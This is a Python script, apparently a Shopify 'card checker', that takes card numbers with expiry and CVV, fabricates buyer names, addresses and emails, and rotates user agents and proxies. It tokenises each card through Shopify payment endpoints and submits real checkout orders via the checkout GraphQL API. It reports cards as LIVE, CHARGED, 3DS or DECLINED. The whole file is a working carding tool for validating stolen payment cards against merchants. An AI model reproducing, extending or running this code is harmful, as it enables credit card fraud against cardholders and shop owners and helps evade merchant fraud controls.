"""محرك فحص شوبيفاي — Credit: Eng • obeida hamdan"""
import asyncio
import random
import re
import time
from urllib.parse import urlparse

import httpx

try:
    from fake_useragent import UserAgent
except Exception:
    UserAgent = None

CREDIT = "Eng • obeida hamdan"

FALLBACK_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
]


def rua():
    if UserAgent:
        try:
            return UserAgent().random
        except Exception:
            pass
    return random.choice(FALLBACK_UAS)


ADDRESSES = [
    {"add1": "123 Main St", "city": "Portland", "st": "ME", "zip": "04101"},
    {"add1": "456 Oak Ave", "city": "Portland", "st": "ME", "zip": "04102"},
    {"add1": "789 Pine Rd", "city": "Bangor", "st": "ME", "zip": "04401"},
    {"add1": "654 Maple Dr", "city": "Lewiston", "st": "ME", "zip": "04240"},
]
FIRST = ["John", "Emily", "Alex", "Sarah", "Michael", "Jessica", "David"]
LAST = ["Smith", "Johnson", "Williams", "Brown", "Garcia", "Miller"]
PHONES = ["2025550199", "3105551234", "4155559876", "6175550123", "2125559999"]


def find_between(s, a, b):
    try:
        return s.split(a)[1].split(b)[0] if a in s and b in s else ""
    except Exception:
        return ""


def identity():
    a = random.choice(ADDRESSES)
    f, l = random.choice(FIRST), random.choice(LAST)
    return {"fname": f, "lname": l,
            "email": f"{f.lower()}.{l.lower()}{random.randint(1, 9999)}@gmail.com",
            "phone": random.choice(PHONES), "add1": a["add1"], "city": a["city"],
            "st": a["st"], "zip": a["zip"]}


def luhn(n):
    n = re.sub(r"\D", "", n or "")
    if not 12 <= len(n) <= 19:
        return False
    t, alt = 0, False
    for ch in reversed(n):
        d = int(ch)
        if alt:
            d *= 2
            if d > 9:
                d -= 9
        t += d
        alt = not alt
    return t % 10 == 0


def parse_card(raw):
    parts = [p for p in re.split(r"[|/:\s]+", (raw or "").strip().replace(" ", "")) if p]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[:4]
    if not all(x.isdigit() for x in (cc, mm, yy, cvv)):
        return None
    if len(yy) == 2:
        yy = "20" + yy
    if not luhn(cc):
        return None
    return cc, mm.zfill(2), yy, cvv


def mask(cc):
    cc = re.sub(r"\D", "", cc or "")
    return f"{cc[:6]}******{cc[-4:]}" if len(cc) >= 10 else cc


def normalize(site):
    site = (site or "").strip().rstrip("/")
    if not site.startswith("http"):
        site = "https://" + site
    if "." not in urlparse(site).netloc:
        raise ValueError("رابط غير صحيح")
    return site


class ShopifyChecker:
    def __init__(self, timeout=30.0):
        self.timeout = timeout

    async def _variant(self, session, site):
        try:
            r = await session.get(f"{site}/products.json?limit=1")
            if r.status_code == 200:
                p = r.json()["products"][0]
                v = p["variants"][0]
                return p["handle"], v["id"], v.get("price"), p.get("title", "")
        except Exception:
            pass
        r = await session.get(site)
        m = re.search(r"/products/([A-Za-z0-9\-_]+)", r.text)
        if not m:
            raise RuntimeError("لا يوجد منتج")
        h = m.group(1)
        d = (await session.get(f"{site}/products/{h}.js")).json()
        v = d["variants"][0]
        pr = v.get("price", 0)
        return h, v["id"], f"{pr / 100:.2f}" if isinstance(pr, int) else str(pr), d.get("title", "")

    async def _token(self, session, site, cc, mm, yy, cvv, name):
        eps = ["https://deposit.us.shopifycs.com/sessions",
               "https://checkout.pci.shopifyinc.com/sessions",
               "https://checkout.shopifycs.com/sessions"]
        body = {"credit_card": {"number": cc, "month": mm, "year": yy,
                                "verification_value": cvv, "name": name},
                "payment_session_scope": urlparse(site).netloc}
        last = {"status": "ERROR", "message": "تعذر إنشاء جلسة دفع"}
        for ep in eps:
            try:
                r = await session.post(ep, json=body, headers={
                    "accept": "application/json", "content-type": "application/json",
                    "origin": "https://checkout.shopifycs.com",
                    "referer": "https://checkout.shopifycs.com/", "user-agent": rua()})
                if r.status_code == 200 and r.json().get("id"):
                    return {"status": "OK", "id": r.json()["id"]}
                msg = r.text
                try:
                    e = (r.json().get("errors") or [{}])[0]
                    msg = e.get("message") or e.get("code") or msg
                except Exception:
                    pass
                last = {"status": "DECLINED", "message": str(msg)[:180]}
            except Exception as e:
                last = {"status": "ERROR", "message": type(e).__name__}
        return last

    async def check(self, site, cc, mm, yy, cvv, mode="charge", proxy=None, log=None):
        log = log or (lambda m: None)
        t0 = time.monotonic()
        res = {"status": "ERROR", "message": "", "order": None, "price": "",
               "site": site, "card": mask(cc), "title": "", "proxy": proxy or "direct"}

        def done(st, msg, **kw):
            res.update(status=st, message=msg, elapsed=round(time.monotonic() - t0, 1), **kw)
            return res

        try:
            site = normalize(site)
            res["site"] = site
        except Exception as e:
            return done("ERROR", str(e))

        ident = identity()
        name = f"{ident['fname']} {ident['lname']}"
        kw = {"follow_redirects": True, "timeout": self.timeout}
        if proxy:
            kw["proxy"] = proxy

        try:
            async with httpx.AsyncClient(**kw) as s:
                if mode == "auth":
                    t = await self._token(s, site, cc, mm, yy, cvv, name)
                    return done("LIVE", "البطاقة سليمة ✅") if t["status"] == "OK" \
                        else done(t["status"], t["message"])

                handle, vid, price, title = await self._variant(s, site)
                res["price"], res["title"] = price or "", title or ""
                log(f"{title} | {price}")

                ph = {"accept": "text/html,*/*", "user-agent": rua()}
                await s.get(f"{site}/products/{handle}", headers=ph)
                await s.get(f"{site}/cart.js", headers=ph)
                if (await s.post(f"{site}/cart/add.js", headers=ph,
                                 data={"id": str(vid), "quantity": "1",
                                       "form_type": "product"})).status_code != 200:
                    return done("ERROR", "فشل الإضافة للسلة")

                cart = (await s.get(f"{site}/cart.js", headers=ph)).json()
                token = cart.get("token")
                if not token:
                    return done("ERROR", "تعذر قراءة توكن السلة")

                ch = {"accept": "text/html,*/*",
                      "content-type": "application/x-www-form-urlencoded",
                      "origin": site, "referer": f"{site}/cart",
                      "user-agent": ph["user-agent"]}
                await s.get(f"{site}/checkout", headers=ch)
                body = (await s.post(f"{site}/cart", headers=ch,
                                     data={"checkout": "", "updates[]": "1"})).text

                m = re.search(r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"', body)
                st = m.group(1) if m else None
                qt = find_between(body, "queueToken&quot;:&quot;", "&quot;")
                sid_ = find_between(body, "stableId&quot;:&quot;", "&quot;")
                pm = find_between(body, "paymentMethodIdentifier&quot;:&quot;", "&quot;")
                if not st:
                    return done("ERROR", "تعذر توكن الجلسة")

                t = await self._token(s, site, cc, mm, yy, cvv, name)
                if t["status"] != "OK":
                    return done(t["status"], t["message"])

                addr = {"streetAddress": {
                    "address1": ident["add1"], "address2": "", "city": ident["city"],
                    "countryCode": "US", "postalCode": ident["zip"], "company": "",
                    "firstName": ident["fname"], "lastName": ident["lname"],
                    "zoneCode": ident["st"], "phone": ident["phone"]}}

                gh = {"accept": "application/json", "content-type": "application/json",
                      "origin": site, "referer": f"{site}/", "user-agent": ph["user-agent"],
                      "x-checkout-one-session-token": st,
                      "x-checkout-web-deploy-stage": "production",
                      "x-checkout-web-server-handling": "fast",
                      "x-checkout-web-source-id": token}

                def gql_body(attempt):
                    return {
                        "query": "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl queueToken __typename}...on CheckpointDenied{redirectUrl __typename}...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}",
                        "variables": {"input": {
                            "checkpointData": None,
                            "sessionInput": {"sessionToken": st},
                            "queueToken": qt,
                            "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                            "delivery": {"deliveryLines": [{
                                "selectedDeliveryStrategy": {
                                    "deliveryStrategyMatchingConditions": {
                                        "estimatedTimeInTransit": {"any": True},
                                        "shipments": {"any": True}},
                                    "options": {}},
                                "targetMerchandiseLines": {"lines": [{"stableId": sid_}]},
                                "destination": addr,
                                "deliveryMethodTypes": ["SHIPPING"],
                                "expectedTotalPrice": {"any": True},
                                "destinationChanged": True}],
                                "noDeliveryRequired": [], "useProgressiveRates": False,
                                "prefetchShippingRatesStrategy": None},
                            "merchandise": {"merchandiseLines": [{
                                "stableId": sid_,
                                "merchandise": {"productVariantReference": {
                                    "id": f"gid://shopify/ProductVariantMerchandise/{vid}",
                                    "variantId": f"gid://shopify/ProductVariant/{vid}",
                                    "properties": [], "sellingPlanId": None,
                                    "sellingPlanDigest": None}},
                                "quantity": {"items": {"value": 1}},
                                "expectedTotalPrice": {"any": True},
                                "lineComponentsSource": None, "lineComponents": []}]},
                            "payment": {"totalAmount": {"any": True},
                                        "paymentLines": [{
                                            "paymentMethod": {"directPaymentMethod": {
                                                "paymentMethodIdentifier": pm,
                                                "sessionId": t["id"],
                                                "billingAddress": addr,
                                                "cardSource": None}},
                                            "amount": {"any": True}, "dueAt": None}],
                                        "billingAddress": addr},
                            "buyerIdentity": {
                                "buyerIdentity": {"presentmentCurrency": "USD", "countryCode": "US"},
                                "contactInfoV2": {"emailOrSms": {"value": ident["email"],
                                                                 "emailOrSmsChanged": False}},
                                "marketingConsent": [{"email": {"value": ident["email"]}}],
                                "shopPayOptInPhone": {"countryCode": "US"}},
                            "tip": {"tipLines": []},
                            "taxes": {"proposedAllocations": None,
                                      "proposedTotalAmount": {"value": {"amount": "0",
                                                                        "currencyCode": "USD"}},
                                      "proposedTotalIncludedAmount": None,
                                      "proposedMixedStateTotalAmount": None,
                                      "proposedExemptions": []},
                            "note": {"message": None, "customAttributes": []},
                            "localizationExtension": {"fields": []},
                            "nonNegotiableTerms": None,
                            "scriptFingerprint": {"signature": None, "signatureUuid": None,
                                                  "lineItemScriptChanges": [],
                                                  "paymentScriptChanges": [],
                                                  "shippingScriptChanges": []},
                            "optionalDuties": {"buyerRefusesDuties": False}},
                            "attemptToken": attempt, "metafields": [],
                            "analytics": {
                                "requestUrl": f"{site}/checkouts/cn/{token}",
                                "pageId": f"{random.randint(10**7, 10**8 - 1):08x}-"
                                          f"{random.randint(1000, 9999):04X}-"
                                          f"{random.randint(1000, 9999):04X}-"
                                          f"{random.randint(1000, 9999):04X}-"
                                          f"{random.randint(10**11, 10**12 - 1):012X}"}},
                        "operationName": "SubmitForCompletion"}

                url = f"{site}/checkouts/unstable/graphql"
                soft = {"TAX_NEW_TAX_MUST_BE_ACCEPTED", "WAITING_PENDING_TERMS"}

                for attempt in range(2):
                    r = await s.post(url, headers=gh, json=gql_body(f"{token}-{random.random()}"))
                    if r.status_code != 200:
                        if attempt == 0:
                            await asyncio.sleep(2)
                            continue
                        return done("ERROR", f"GraphQL {r.status_code}")

                    node = (r.json().get("data") or {}).get("submitForCompletion") or {}
                    tn = node.get("__typename")

                    if tn == "Throttled":
                        await asyncio.sleep(min(node.get("pollAfter") or 3, 8))
                        continue
                    if tn == "CheckpointDenied":
                        return done("ERROR", "تحقق Checkpoint مطلوب")
                    if tn == "SubmitRejected":
                        codes = [e.get("code") for e in node.get("errors", [])]
                        msgs = [e.get("localizedMessage") for e in node.get("errors", [])
                                if e.get("localizedMessage")]
                        hard = [c for c in codes if c not in soft]
                        if hard:
                            return done("DECLINED", msgs[0] if msgs else ", ".join(hard))
                        await asyncio.sleep(2)
                        continue
                    if tn == "SubmitFailed":
                        return done("DECLINED", node.get("reason") or "فشل الإرسال")

                    rid = (node.get("receipt") or {}).get("id")
                    if not rid:
                        await asyncio.sleep(2)
                        continue

                    poll = {"query": "query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}",
                            "variables": {"receiptId": rid, "sessionToken": st},
                            "operationName": "PollForReceipt"}

                    for _ in range(10):
                        await asyncio.sleep(3)
                        pr = await s.post(url, headers=gh, json=poll)
                        if pr.status_code != 200:
                            continue
                        rc = (pr.json().get("data") or {}).get("receipt") or {}
                        rt = rc.get("__typename")
                        if rt == "ProcessedReceipt" or "orderIdentity" in rc:
                            return done("CHARGED", "تم الشحن 💰",
                                        order=str((rc.get("orderIdentity") or {}).get("id", "N/A")))
                        if rt == "ActionRequiredReceipt":
                            return done("3DS", "مقبولة — 3DS مطلوب ✅")
                        if rt == "FailedReceipt":
                            pf = ((rc.get("processingError") or {}).get("paymentFailed")
                                  or (rc.get("processingError") or {}).get("__typename") or {})
                            msg = (pf.get("messageUntranslated") or pf.get("code")) \
                                if isinstance(pf, dict) else "مرفوضة"
                            return done("DECLINED", str(msg or "مرفوضة"))
                    return done("UNKNOWN", "لا رد نهائي — راجع يدوياً")
                return done("ERROR", "فشلت المحاولات")
        except httpx.TimeoutException:
            return done("ERROR", "مهلة")
        except Exception as e:
            return done("ERROR", f"{type(e).__name__}: {e}"[:180])
